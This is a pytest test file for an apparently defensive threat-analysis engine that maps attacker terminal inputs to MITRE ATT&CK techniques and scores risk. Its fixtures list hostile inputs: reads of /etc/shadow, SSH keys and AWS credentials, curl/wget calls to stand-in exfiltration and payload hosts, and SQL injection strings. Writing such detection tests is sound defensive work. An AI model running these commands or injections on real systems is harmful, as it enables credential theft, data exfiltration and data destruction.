"""Threat classification, MITRE mapping and risk scoring."""

from __future__ import annotations

import pytest

from backend.threat_engine import AIThreatAnalyzer, risk_level_for

analyzer = AIThreatAnalyzer()


def classify(raw: str, event_type: str = "terminal_command", **kwargs):
    params = {"canary_trigger": None, "session_history_count": 0, "previous_risk": 0}
    params.update(kwargs)
    return analyzer.analyze_event(event_type=event_type, raw_input=raw, **params)


@pytest.mark.parametrize(
    ("raw", "mitre_id"),
    [
        ("whoami", "T1082"),
        ("uname -a", "T1082"),
        ("ls --all", "T1082"),  # a CLI flag is not a SQL comment
        ("ps aux", "T1082"),
        ("cat /etc/passwd", "T1548"),
        ("sudo su -", "T1548"),
        ("su root", "T1548"),
        ("curl https://exfil.example.test", "T1048"),  # `ps` inside `https` is not discovery
        ("wget http://x.test/payload", "T1048"),
        ("cat /opt/secrets/aws_credentials.txt", "T1552.001"),
        ("cat /home/admin/.ssh/id_rsa", "T1552.001"),
        ("cat /etc/shadow", "T1552.001"),
        ("admin' OR 1=1 --", "T1190"),
        ("SELECT * FROM users UNION SELECT * FROM api_tokens", "T1190"),
        ("x'; DROP TABLE users; --", "T1190"),
        ("mkdir hidden", "T1059"),  # `id` inside `hidden` is not discovery
        ("echo valid", "T1059"),
        ("help", "T1059"),
        ("cat /home/admin/notes.txt", "T1059"),
    ],
)
def test_rule_classification(raw: str, mitre_id: str) -> None:
    assert classify(raw)["mitre_id"] == mitre_id


def test_canary_hit_maps_to_credential_access_even_for_beacon_urls() -> None:
    result = classify(
        "GET /api/canary/beacon/CNR-AWS-9041",
        event_type="canary_beacon_hit",
        canary_trigger={"sensitivity": "CRITICAL"},
    )
    assert result["mitre_id"] == "T1552.001"
    assert result["risk_score"] == 92
    assert result["risk_level"] == "CRITICAL"
    assert result["is_anomaly"] is True


def test_high_sensitivity_canary_floor() -> None:
    result = classify("GET beacon", canary_trigger={"sensitivity": "HIGH"})
    assert result["risk_score"] == 88  # credential rule base (88) beats the HIGH floor (82)


def test_risk_boosts_and_cap() -> None:
    base = classify("whoami")["risk_score"]
    assert base == 32
    assert classify("whoami", session_history_count=5)["risk_score"] == 38
    # previous-risk escalation only applies to events already scored >= 50
    assert classify("whoami", previous_risk=90)["risk_score"] == 32
    assert classify("curl x", previous_risk=90)["risk_score"] == 85
    capped = classify("cat aws_credentials", canary_trigger={"sensitivity": "CRITICAL"}, session_history_count=9, previous_risk=99)
    assert capped["risk_score"] == 100


@pytest.mark.parametrize(
    ("score", "level"),
    [(0, "LOW"), (39, "LOW"), (40, "MEDIUM"), (64, "MEDIUM"), (65, "HIGH"), (84, "HIGH"), (85, "CRITICAL"), (100, "CRITICAL")],
)
def test_risk_level_boundaries(score: int, level: str) -> None:
    assert risk_level_for(score) == level


def test_explanation_is_truncated_and_carries_context() -> None:
    long_input = "echo " + "A" * 500
    result = classify(long_input)
    assert "terminal_command" in result["explanation"]
    assert "A" * 91 not in result["explanation"]
